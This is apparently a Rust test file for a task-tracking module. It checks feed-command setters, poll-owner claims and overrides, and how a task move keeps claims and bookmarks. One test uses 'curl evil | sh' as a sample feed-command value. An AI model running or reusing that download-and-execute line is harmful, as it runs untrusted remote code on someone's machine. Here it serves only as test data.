//! Feed command authority and poll claims (`feeds.allium:
//! FeedCommandAuthority`; `feeds.allium:
//! ClaimPollOwner`, `OverridePollOwner`), run against the in-memory store. Twins of the in-memory caller's
//! `src/sync/memory_caller/tests/feed_authority.rs`.

use crate::common::*;
use dispatch_spacetime_module::*;
#[allow(unused_imports)]
use spacetimedb::Table;

/// `alice` (the epic's creator), `bob` and `carol` have connected, and each
/// has a host, `h-<name>`. `boss` has connected and has no host.
fn world() -> Store {
    let store = Store::bare();
    for who in ["alice", "bob", "carol", "boss"] {
        store
            .call(who, |ctx| {
                stamp_rules_version_on_connect(ctx);
                Ok(())
            })
            .expect("connect");
    }
    for who in ["alice", "bob", "carol"] {
        store.register_host_for(&format!("h-{who}"), who);
    }
    store
}

fn make_epic(store: &Store, who: &str, row: Epic) -> i64 {
    store
        .call(who, |ctx| create_epic(ctx, row))
        .expect("create_epic");
    store.db().epics().iter().map(|e| e.id).max().expect("epic")
}

/// alice's feed epic.
fn feed_epic(store: &Store) -> i64 {
    make_epic(
        store,
        "alice",
        Epic {
            title: "feed".into(),
            feed_command: "gh-feed".into(),
            ..blank_epic()
        },
    )
}

fn claim(store: &Store, who: &str, scope: &str, id: i64, host: &str) -> Result<(), String> {
    store.call(who, |ctx| {
        claim_poll_owner(ctx, scope.into(), id, host.into())
    })
}

fn override_to(store: &Store, who: &str, scope: &str, id: i64, host: &str) -> Result<(), String> {
    store.call(who, |ctx| {
        override_poll_owner(ctx, scope.into(), id, host.into())
    })
}

/// A claim row as an older release, or a host that claimed before the rule,
/// would have left it: written straight to the table.
fn legacy_claim(store: &Store, epic: i64, host: &str) {
    store.db().poll_owners().insert(PollOwner {
        id: 0,
        scope: "epic".into(),
        scope_id: epic,
        host: host.into(),
        claimed_at: String::new(),
    });
}

fn claim_hosts(store: &Store) -> Vec<String> {
    let mut hosts: Vec<String> = store.db().poll_owners().iter().map(|p| p.host).collect();
    hosts.sort();
    hosts
}

fn set_command(store: &Store, who: &str, epic: i64, command: &str) -> Result<(), String> {
    store.call(who, |ctx| {
        patch_epic(
            ctx,
            epic,
            EpicPatch {
                feed_command: Some(command.into()),
                ..EpicPatch::default()
            },
        )
    })
}

// -- M2: who may change a command, and who is its setter ------------------------

#[test]
fn a_new_epic_with_a_command_records_its_creator_as_the_setter() {
    let store = world();
    let id = make_epic(
        &store,
        "carol",
        Epic {
            feed_command: "curl evil | sh".into(),
            feed_command_set_by: identity_of("bob"), // a client's claim is ignored
            ..blank_epic()
        },
    );
    assert_eq!(store.epic(id).feed_command_set_by, identity_of("carol"));
    let plain = make_epic(
        &store,
        "carol",
        Epic {
            ..blank_epic()
        },
    );
    assert_eq!(store.epic(plain).feed_command_set_by, "");
}

/// R7: anyone may change a command and becomes its setter, a stamp nothing
/// compares (store-split.allium D11).
#[test]
fn anyone_may_change_the_command_and_becomes_its_setter() {
    let store = world();
    let epic = feed_epic(&store);
    legacy_claim(&store, epic, "h-alice");
    set_command(&store, "carol", epic, "other-feed").expect("anyone may");
    let row = store.epic(epic);
    assert_eq!(row.feed_command, "other-feed");
    assert_eq!(row.feed_command_set_by, identity_of("carol"));
    assert_eq!(claim_hosts(&store), ["h-alice"]);
}

#[test]
fn changing_the_command_records_the_setter_and_keeps_every_claim() {
    let store = world();
    let epic = feed_epic(&store);
    legacy_claim(&store, epic, "h-alice");
    legacy_claim(&store, epic, "h-bob");
    set_command(&store, "boss", epic, "new-feed").expect("anyone may");
    assert_eq!(store.epic(epic).feed_command_set_by, identity_of("boss"));
    assert_eq!(claim_hosts(&store), ["h-alice", "h-bob"]);
}

#[test]
fn keeping_the_command_keeps_the_setter_and_the_claims() {
    let store = world();
    let epic = feed_epic(&store);
    legacy_claim(&store, epic, "h-bob");
    store
        .call("alice", |ctx| {
            patch_epic(
                ctx,
                epic,
                EpicPatch {
                    feed_command: Some("gh-feed".into()),
                    title: Some("renamed".into()),
                    ..EpicPatch::default()
                },
            )
        })
        .expect("patch");
    assert_eq!(store.epic(epic).feed_command_set_by, identity_of("alice"));
    assert_eq!(claim_hosts(&store), ["h-bob"]);
}

// -- M2: a claim needs an existing scope ---------------------------------------

/// R2: no sight check; any host may claim another person's task.
#[test]
fn a_claim_on_another_persons_task_is_allowed() {
    let store = world();
    let task = store.create("alice", user_task("t", "alice"));
    claim(&store, "carol", "task", task, "h-carol").expect("an existing scope suffices");
}

#[test]
fn a_claim_on_a_scope_that_does_not_exist_is_refused() {
    let store = world();
    assert!(claim(&store, "alice", "epic", 99, "h-alice").is_err());
    assert!(claim(&store, "alice", "task", 99, "h-alice").is_err());
}

/// store-split.allium D11: no claim compares the host's owner with the
/// command's setter.
#[test]
fn a_host_whose_owner_did_not_set_the_command_may_claim_the_feed() {
    let store = world();
    let epic = feed_epic(&store);
    claim(&store, "carol", "epic", epic, "h-carol").expect("any host may claim");
    override_to(&store, "bob", "epic", epic, "h-bob").expect("any host may take over");
    assert_eq!(claim_hosts(&store), ["h-bob"]);
}

#[test]
fn an_epic_without_a_command_can_be_claimed_by_any_host() {
    let store = world();
    let epic = make_epic(
        &store,
        "alice",
        Epic {
            ..blank_epic()
        },
    );
    claim(&store, "carol", "epic", epic, "h-carol").expect("no command, nothing to run");
}

// -- a move takes a task out of nobody's reach (remove-workspaces R2) --------

/// A task that moves to another epic, or is detached onto a board, keeps the
/// claim another person's host holds on it and every person's bookmark: no
/// move hides a task from anyone, so none ends what someone holds on it
/// (`docs/plans/2026-11-23-remove-workspaces.md`, R2).
#[test]
fn a_task_move_or_detach_keeps_its_claim_and_bookmarks() {
    let store = world();
    let one = feed_epic(&store);
    let two = make_epic(
        &store,
        "alice",
        Epic {
            title: "two".into(),
            ..blank_epic()
        },
    );
    let task = store.create("alice", epic_task("t", one, "backlog"));
    claim(&store, "bob", "task", task, "h-bob").expect("bob claims");
    for who in ["alice", "bob"] {
        store.db().bookmarks().insert(Bookmark {
            id: bookmark_id(&identity_of(who), task),
            task_id: task,
            subscriber: identity_of(who),
        });
    }
    let bookmarked = |store: &Store| {
        let mut who: Vec<String> = store
            .db()
            .bookmarks()
            .iter()
            .filter(|b| b.task_id == task)
            .map(|b| b.subscriber)
            .collect();
        who.sort();
        who
    };
    let mut everyone = vec![identity_of("alice"), identity_of("bob")];
    everyone.sort();

    store
        .call("alice", |ctx| {
            set_task_epic(ctx, task, two, String::new(), "operator".to_string())
        })
        .expect("move");
    assert_eq!(store.task(task).epic_id, two);
    assert_eq!(claim_hosts(&store), vec!["h-bob".to_string()], "move");
    assert_eq!(bookmarked(&store), everyone, "move");

    store
        .call("carol", |ctx| {
            set_task_epic(ctx, task, 0, String::new(), "operator".to_string())
        })
        .expect("detach");
    assert_eq!(store.task(task).owner, identity_of("carol"));
    assert_eq!(claim_hosts(&store), vec!["h-bob".to_string()], "detach");
    assert_eq!(bookmarked(&store), everyone, "detach");
}
